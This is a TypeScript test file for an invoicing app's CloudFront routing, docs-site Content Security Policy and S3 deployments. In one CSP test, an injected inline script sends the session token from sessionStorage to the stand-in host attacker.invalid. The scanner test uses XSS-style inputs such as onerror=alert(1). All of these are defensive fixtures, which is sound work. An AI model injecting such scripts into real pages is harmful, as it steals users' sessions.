import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, unlinkSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { runInNewContext } from 'node:vm';
import { App } from 'aws-cdk-lib';
import { Template } from 'aws-cdk-lib/assertions';
import { ApplicationStack } from '../src/application-stack.js';
import { DataStack } from '../src/data-stack.js';
import { CLOUDFRONT_CSP_MAX_LENGTH, computeDocsCsp, DOCS_CSP_ALLOWLIST, DOCS_KEY_PREFIX, docsContentSecurityPolicy, docsCspForBuild, readDocsCspAllowlist, scanHtml } from '../src/docs-site.js';
import { LEGACY_GUIDE_REDIRECTS, spaRouterCode } from '../src/spa-router.js';
import { inlineCode } from './support/synth-profile.js';
import { FIXTURE_SCRIPT, FIXTURE_SCRIPT_HASH, fixturePage, siteFixture } from './support/site.js';

const repoRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const env = { account: '111111111111', region: 'eu-south-1' };

function route(uri: string, headers: Record<string, string> = {}, domainName?: string, querystring: Record<string, { value: string }> = {}) {
  const request = { uri, querystring, headers: Object.fromEntries(Object.entries({ host: domainName ?? 'd123.cloudfront.net', ...headers }).map(([name, value]) => [name, { value }])) };
  return runInNewContext(`${spaRouterCode(domainName)}; handler(event);`, { event: { request } });
}

test('SpaRouter maps /docs paths to index.html and never to the SPA, while SPA deep links still load the app', () => {
  for (const domainName of [undefined, 'openfatture.com']) {
    const uri = (path: string) => route(path, {}, domainName).uri;
    assert.equal(uri('/docs/it/'), '/docs/it/index.html');
    assert.equal(uri('/docs/en/guides/self-hosting-and-sdi/'), '/docs/en/guides/self-hosting-and-sdi/index.html');
    assert.equal(uri('/docs/en/guides/self-hosting-and-sdi'), '/docs/en/guides/self-hosting-and-sdi/index.html', 'an extensionless docs path is a directory');
    assert.equal(uri('/docs/it'), '/docs/it/index.html');
    for (const file of ['/docs/_astro/page.abc123.js', '/docs/pagefind/pagefind.js', '/docs/pagefind/wasm.it.pagefind', '/docs/llms.txt', '/docs/sitemap-index.xml']) assert.equal(uri(file), file);
    for (const deepLink of ['/documents', '/documents/inv_123', '/auth/callback', '/docsy', '/documentation/x']) assert.equal(uri(deepLink), '/index.html', deepLink);
    assert.equal(uri('/assets/app.js'), '/assets/app.js');
    assert.equal(uri('/config.json'), '/config.json');
  }
});

test('/docs redirects by Accept-Language to /docs/it/ or /docs/en/, Italian by default', () => {
  const location = (acceptLanguage?: string, uri = '/docs/') => {
    const result = route(uri, acceptLanguage === undefined ? {} : { 'accept-language': acceptLanguage });
    assert.equal(result.statusCode, 302);
    assert.equal(result.headers['cache-control'].value, 'no-store');
    return result.headers.location.value;
  };
  assert.equal(location(undefined), '/docs/it/');
  assert.equal(location(undefined, '/docs'), '/docs/it/');
  assert.equal(location('en-GB,en;q=0.9'), '/docs/en/');
  assert.equal(location('it-IT,it;q=0.9,en-US;q=0.8,en;q=0.7'), '/docs/it/');
  assert.equal(location('de-DE,de;q=0.9,en;q=0.5'), '/docs/en/', 'the best supported language wins');
  assert.equal(location('en;q=0.2, it;q=0.8'), '/docs/it/', 'quality, not order, decides');
  assert.equal(location('fr-FR, *;q=0.5'), '/docs/it/');
  assert.equal(location('en;q=0'), '/docs/it/', 'q=0 means not acceptable');
  assert.equal(route('/docs/', { 'accept-language': 'en' }, undefined, { ref: { value: 'app' } }).headers.location.value, '/docs/en/?ref=app');
});

test('the old static guides redirect permanently to their docs pages, keeping the query string', () => {
  for (const [from, to] of Object.entries(LEGACY_GUIDE_REDIRECTS)) {
    const result = route(from, {}, 'openfatture.com', { from: { value: 'app' } });
    assert.equal(result.statusCode, 301, from);
    assert.equal(result.headers.location.value, `${to}?from=app`);
    const [, locale, ...slug] = to.split('/').filter(Boolean);
    const source = path.join(repoRoot, 'apps/docs/src/content/docs', locale!, `${slug.join('/')}.md`);
    assert.ok(existsSync(source), `${from} redirects to ${to}, which has no page (${source})`);
    // Where no CloudFront runs (vite dev, a self-hosted static server), the stub left in the SPA build redirects the same way.
    const stub = readFileSync(path.join(repoRoot, 'apps/web/public', from), 'utf8');
    assert.match(stub, new RegExp(`<meta http-equiv="refresh" content="0; url=${to}">`), `${from} stub`);
  }
  assert.equal(route('/guida.html').headers.location.value, '/docs/it/guides/guida-rapida-aziende/', 'without a custom domain too');
  const cloudFrontHost = runInNewContext(`${spaRouterCode('openfatture.com')}; handler(event);`, { event: { request: { uri: '/docs/it/', querystring: {}, headers: { host: { value: 'd123.cloudfront.net' } } } } });
  assert.equal(cloudFrontHost.headers.location.value, 'https://openfatture.com/docs/it/', 'the canonical-host redirect comes first');
});

test('the router fits the CloudFront Functions size quota (10 KB)', () => {
  assert.ok(Buffer.byteLength(spaRouterCode('openfatture.com')) < 10 * 1024);
});

test('the docs CSP allows scripts only from self or by hash and fits the CloudFront header limit', () => {
  const policy = docsContentSecurityPolicy([FIXTURE_SCRIPT_HASH, FIXTURE_SCRIPT_HASH]);
  const scripts = /script-src ([^;]+)/.exec(policy)![1]!.split(' ');
  assert.deepEqual(scripts, ["'self'", "'wasm-unsafe-eval'", FIXTURE_SCRIPT_HASH], 'duplicates collapse; no unsafe-inline or unsafe-eval');
  assert.match(policy, /frame-ancestors 'none'/);
  assert.match(policy, /object-src 'none'/);
  assert.match(policy, /connect-src 'self';/, 'no outbound connections from the docs');
  assert.throws(() => docsContentSecurityPolicy(["'unsafe-inline'"]), /Invalid CSP script hash/);
  // Headroom: how many distinct inline scripts the docs can carry before the subdomain fallback is needed.
  const hashes = (count: number) => Array.from({ length: count }, (_, index) => `'sha256-${String(index).padStart(43, 'A')}='`);
  const fits = Array.from({ length: 60 }, (_, count) => count).filter(count => docsContentSecurityPolicy(hashes(count)).length <= CLOUDFRONT_CSP_MAX_LENGTH).pop()!;
  assert.ok(fits >= 20, `only ${fits} script hashes fit`);
  const site = siteFixture('docs-csp-long');
  const tooMany = hashes(fits + 1).map((hash, index) => ({ hash, source: `synthetic script number ${index}`, previous_release: true }));
  assert.match(computeDocsCsp(site.docsDirectory, [{ hash: FIXTURE_SCRIPT_HASH, source: 'the fixture script' }, ...tooMany]).problems.join('\n'), /over CloudFront's 1783/);
});

test('the committed allowlist names every hash with its source, and allows nothing but hashes', () => {
  const allowlist = readDocsCspAllowlist(DOCS_CSP_ALLOWLIST);
  assert.ok(allowlist.length > 0 && allowlist.length <= 12, `${allowlist.length} inline scripts: keep component scripts in files`);
  for (const entry of allowlist) assert.match(entry.source, /\.astro\b/, `${entry.hash} names the component that emits it`);
  const dir = mkdtempSync(path.join(os.tmpdir(), 'openfatture-docs-allowlist-'));
  const write = (record: unknown) => { const file = path.join(dir, `${Math.random()}.json`); writeFileSync(file, JSON.stringify(record)); return file; };
  assert.throws(() => readDocsCspAllowlist(write({ scripts: [{ hash: "'unsafe-inline'", source: 'anything at all' }] })), /must be 'sha256-<base64>'/);
  assert.throws(() => readDocsCspAllowlist(write({ scripts: [{ hash: FIXTURE_SCRIPT_HASH, source: '' }] })), /needs a source/);
  assert.throws(() => readDocsCspAllowlist(write({ scripts: [{ hash: FIXTURE_SCRIPT_HASH, source: 'the fixture script' }, { hash: FIXTURE_SCRIPT_HASH, source: 'the fixture script' }] })), /listed twice/);
  assert.throws(() => readDocsCspAllowlist(path.join(dir, 'missing.json')), /Cannot read the docs CSP allowlist/);
});

test('the policy follows the build it ships with: an unlisted inline script fails, a removed one needs previous_release', () => {
  const entry = { hash: FIXTURE_SCRIPT_HASH, source: 'the fixture script' };
  const site = siteFixture('docs-csp-build');
  const { csp } = computeDocsCsp(site.docsDirectory, [entry]);
  assert.deepEqual(csp?.scriptHashes, [FIXTURE_SCRIPT_HASH]);
  assert.equal(csp?.htmlFiles, 3);
  // An injected or changed inline script (a content PR, a new Starlight version) is refused until it is reviewed and listed.
  const injected = "location='https://attacker.invalid/?t='+encodeURIComponent(sessionStorage.getItem('openfatture.session'))";
  writeFileSync(path.join(site.docsDirectory, 'it', 'index.html'), fixturePage('OpenFatture docs it', [FIXTURE_SCRIPT, injected]));
  const refused = computeDocsCsp(site.docsDirectory, [entry]);
  assert.equal(refused.csp, undefined);
  assert.match(refused.problems.join('\n'), /it\/index\.html: inline script 'sha256-[^']+' is not in apps\/docs\/csp-hashes\.json/);
  assert.throws(() => docsCspForBuild(site.docsDirectory, site.docsCspAllowlist), /cannot be deployed under its CSP/);
  // A hash the build no longer uses must be marked previous_release, and is kept in the policy for that deploy only.
  const old = { hash: `'sha256-${'B'.repeat(43)}='`, source: 'the previous theme script' };
  assert.match(computeDocsCsp(siteFixture('docs-csp-stale').docsDirectory, [entry, old]).problems.join('\n'), /is not in the build\. Mark it previous_release/);
  const transition = computeDocsCsp(siteFixture('docs-csp-transition').docsDirectory, [entry, { ...old, previous_release: true }]).csp!;
  assert.deepEqual(transition.previousRelease, [old.hash]);
  assert.ok(transition.contentSecurityPolicy.includes(old.hash) && transition.contentSecurityPolicy.includes(FIXTURE_SCRIPT_HASH), 'old pages keep working while the deploy uploads the new ones');
  assert.match(computeDocsCsp(siteFixture('docs-csp-used').docsDirectory, [{ ...entry, previous_release: true }]).problems.join('\n'), /marked previous_release .* but the build still uses it/);
  assert.match(computeDocsCsp(mkdtempSync(path.join(os.tmpdir(), 'openfatture-docs-none-')), [entry]).problems[0]!, /no HTML files/);
});

test('the scanner hashes exactly the executed inline scripts and refuses what a hash cannot allow', () => {
  const theme = "\n\t(() => { document.documentElement.dataset.theme = 'dark'; })();\n";
  const html = `<!doctype html><head><script>${theme}</script><script type="module">import "/docs/x.js"</script>`
    + '<script type="module" src="/docs/_astro/page.js"></script><script type="application/ld+json">{"@type":"WebSite"}</script>'
    + `<SCRIPT aria-hidden="true">${theme}</SCRIPT></head><body><a href="/docs/it/" title="say onclick=x">ok</a><!-- <b onclick="x"> --></body>`;
  const { hashes, problems } = scanHtml(html);
  const expected = `'sha256-${createHash('sha256').update(theme).digest('base64')}'`;
  assert.equal(hashes.length, 3, 'external scripts and JSON data blocks are not hashed');
  assert.equal(hashes[0], expected);
  assert.equal(hashes[2], expected);
  assert.deepEqual(problems, [], 'handler-like text inside attribute values and comments is not a handler');
  const refused = scanHtml('<button onclick="go()">x</button><a href="javascript:void(0)">y</a><img src=x.png onerror=alert(1)>').problems;
  assert.equal(refused.length, 3);
  assert.match(refused[0]!, /inline event handler onclick/);
  assert.match(refused[1]!, /javascript: URL/);
  assert.match(refused[2]!, /inline event handler onerror/);
});

const docsDistributionPaths = (template: Template): string[] => Object.entries(template.findResources('Custom::CDKBucketDeployment')).find(([id]) => id.startsWith('DocsDeployment'))![1].Properties.DistributionPaths;

/** What `aws s3 sync --delete` with the deployment's filters deletes: keys under the prefix that the source lacks, except excluded ones. */
function pruned(existing: string[], source: string[], deployment: { DestinationBucketKeyPrefix?: string; Exclude?: string[] }) {
  const prefix = deployment.DestinationBucketKeyPrefix ?? '';
  // The CLI's filters are fnmatch patterns relative to the prefix, where * also matches '/'.
  const excluded = (key: string) => (deployment.Exclude ?? []).some(pattern => new RegExp(`^${pattern.split('*').map(part => part.replace(/[.+?^${}()|[\]\\]/g, '\\$&')).join('.*')}$`).test(key));
  return existing.filter(key => key.startsWith(prefix)).map(key => key.slice(prefix.length)).filter(key => !source.includes(key) && !excluded(key)).map(key => prefix + key);
}

test('the docs get their own behaviour, policy and deployment, and the SPA deployment never prunes docs/', () => {
  const app = new App({ outdir: mkdtempSync(path.join(os.tmpdir(), 'openfatture-docs-synth-')) });
  const data = new DataStack(app, 'Openfatture-prod-Data', { env, stage: 'prod' });
  const site = siteFixture('docs-stack');
  const template = Template.fromStack(new ApplicationStack(app, 'Openfatture-prod-App', { env, data, stage: 'prod', ...site, apiCode: inlineCode(), opsCode: inlineCode(), workerCode: inlineCode(), eventsCode: inlineCode() }));

  const policies = template.findResources('AWS::CloudFront::ResponseHeadersPolicy');
  const policyId = (prefix: string) => Object.keys(policies).find(id => id.startsWith(prefix))!;
  const csp = (id: string) => policies[id]!.Properties.ResponseHeadersPolicyConfig.SecurityHeadersConfig.ContentSecurityPolicy.ContentSecurityPolicy as string;
  const docsCsp = csp(policyId('DocsHeaders'));
  assert.equal(docsCsp, docsCspForBuild(site.docsDirectory, site.docsCspAllowlist));
  assert.ok(docsCsp.includes(FIXTURE_SCRIPT_HASH));
  assert.ok(docsCsp.length <= CLOUDFRONT_CSP_MAX_LENGTH);
  assert.doesNotMatch(/script-src ([^;]+)/.exec(docsCsp)![1]!, /unsafe-inline|'unsafe-eval'/);
  assert.match(csp(policyId('WebHeaders')), /script-src 'self'; /, 'the SPA keeps its strict CSP');
  const docsHeaders = policies[policyId('DocsHeaders')]!.Properties.ResponseHeadersPolicyConfig;
  assert.equal(docsHeaders.SecurityHeadersConfig.FrameOptions.FrameOption, 'DENY');
  assert.ok(docsHeaders.SecurityHeadersConfig.StrictTransportSecurity);
  assert.deepEqual(docsHeaders.CustomHeadersConfig.Items.map((item: { Header: string }) => item.Header).sort(), ['Cache-Control', 'Cross-Origin-Opener-Policy', 'Permissions-Policy']);

  const distribution = Object.values(template.findResources('AWS::CloudFront::Distribution'))[0]!.Properties.DistributionConfig;
  const docsBehaviour = distribution.CacheBehaviors.find((behaviour: { PathPattern: string }) => behaviour.PathPattern === '/docs/*');
  assert.ok(docsBehaviour, 'a /docs/* behaviour exists');
  assert.deepEqual(docsBehaviour.ResponseHeadersPolicyId, { Ref: policyId('DocsHeaders') });
  assert.equal(docsBehaviour.ViewerProtocolPolicy, 'redirect-to-https');
  assert.equal(docsBehaviour.TargetOriginId, distribution.DefaultCacheBehavior.TargetOriginId, 'same private bucket origin');
  assert.deepEqual(docsBehaviour.FunctionAssociations, distribution.DefaultCacheBehavior.FunctionAssociations, 'the same SpaRouter, on viewer request');
  // Hashed bundles and the search index are edge-cached (so compressed) under the same policy, and match before /docs/*.
  const patterns = distribution.CacheBehaviors.map((behaviour: { PathPattern: string }) => behaviour.PathPattern);
  const assetsCache = distribution.CacheBehaviors.find((behaviour: { PathPattern: string }) => behaviour.PathPattern === '/assets/*').CachePolicyId;
  for (const pattern of ['/docs/_astro/*', '/docs/pagefind/*']) {
    const behaviour = distribution.CacheBehaviors.find((candidate: { PathPattern: string }) => candidate.PathPattern === pattern);
    assert.ok(patterns.indexOf(pattern) < patterns.indexOf('/docs/*'), `${pattern} is matched before /docs/*`);
    assert.deepEqual(behaviour.CachePolicyId, assetsCache, `${pattern} uses the edge cache with gzip and Brotli`);
    assert.deepEqual(behaviour.ResponseHeadersPolicyId, { Ref: policyId('DocsHeaders') }, `${pattern} keeps the docs headers`);
    assert.equal(behaviour.Compress, true);
  }
  assert.ok(docsDistributionPaths(template).includes('/docs/*'), 'every docs deploy invalidates the cached docs files');
  // A missing key is S3's 403: the distribution answers it with the bilingual docs 404 page, briefly cached.
  assert.deepEqual(distribution.CustomErrorResponses, [{ ErrorCode: 403, ResponseCode: 404, ResponsePagePath: '/docs/404.html', ErrorCachingMinTTL: 10 }]);
  assert.deepEqual(distribution.DefaultCacheBehavior.ResponseHeadersPolicyId, { Ref: policyId('WebHeaders') });

  template.resourceCountIs('Custom::CDKBucketDeployment', 2);
  const deployments = template.findResources('Custom::CDKBucketDeployment');
  const props = (prefix: string) => Object.entries(deployments).find(([id]) => id.startsWith(prefix))![1].Properties;
  const web = props('WebDeployment');
  const docs = props('DocsDeployment');
  assert.deepEqual(web.DestinationBucketName, docs.DestinationBucketName, 'one web bucket');
  assert.equal(web.Prune, true);
  assert.deepEqual(web.Exclude, ['docs/*']);
  assert.equal(web.DestinationBucketKeyPrefix, undefined);
  assert.equal(docs.Prune, true);
  assert.equal(docs.DestinationBucketKeyPrefix, DOCS_KEY_PREFIX);
  assert.deepEqual(docs.DistributionPaths, ['/docs/*']);
  const bucket = ['index.html', 'config.json', 'assets/old.js', 'docs/it/index.html', 'docs/_astro/page.js', 'docs/pagefind/pagefind.js', 'docsy.html'];
  assert.deepEqual(pruned(bucket, ['index.html', 'config.json'], web), ['assets/old.js', 'docsy.html'], 'an SPA deploy prunes only SPA files');
  assert.deepEqual(pruned(bucket, ['it/index.html', 'pagefind/pagefind.js'], docs), ['docs/_astro/page.js'], 'a docs deploy prunes only below docs/');
  // One handler Lambda serves both deployments, logging to the existing WebDeploymentLogs group.
  const handlers = Object.values(template.findResources('AWS::Lambda::Function')).filter(fn => fn.Properties.Layers);
  assert.equal(handlers.length, 1);
  assert.match(handlers[0]!.Properties.LoggingConfig.LogGroup.Ref, /^WebDeploymentLogs[0-9A-F]{8}$/);
});

test('synthesis fails without a docs build, and the web build may not claim the docs prefix', () => {
  const build = (overrides: Partial<ReturnType<typeof siteFixture>>) => {
    const app = new App({ outdir: mkdtempSync(path.join(os.tmpdir(), 'openfatture-docs-missing-')) });
    const data = new DataStack(app, 'Openfatture-prod-Data', { env, stage: 'prod' });
    return () => new ApplicationStack(app, 'Openfatture-prod-App', { env, data, stage: 'prod', ...siteFixture('docs-missing'), ...overrides, apiCode: inlineCode(), opsCode: inlineCode(), workerCode: inlineCode(), eventsCode: inlineCode() });
  };
  assert.throws(build({ docsDirectory: mkdtempSync(path.join(os.tmpdir(), 'openfatture-docs-empty-')) }), /Build the docs first/);
  assert.throws(build({ docsCspAllowlist: path.join(os.tmpdir(), 'openfatture-no-such-csp-hashes.json') }), /Cannot read the docs CSP allowlist/);
  // A docs build whose inline scripts changed after the allowlist was reviewed (a plain `astro build`, a failed
  // docs-csp run, a content change) never synthesizes: the policy could not match the pages it deploys.
  const stale = siteFixture('docs-stale');
  writeFileSync(path.join(stale.docsDirectory, 'en', 'index.html'), fixturePage('OpenFatture docs en', ["document.body.dataset.menu = 'open';"]));
  assert.throws(build(stale), /en\/index\.html: inline script 'sha256-[^']+' is not in apps\/docs\/csp-hashes\.json/);
  const noNotFound = siteFixture('docs-no-404');
  unlinkSync(path.join(noNotFound.docsDirectory, '404.html'));
  assert.throws(build(noNotFound), /404\.html is missing/);
  const web = siteFixture('docs-in-web').webDirectory;
  mkdirSync(path.join(web, 'docs'));
  assert.throws(build({ webDirectory: web }), /must not contain docs\//);
});
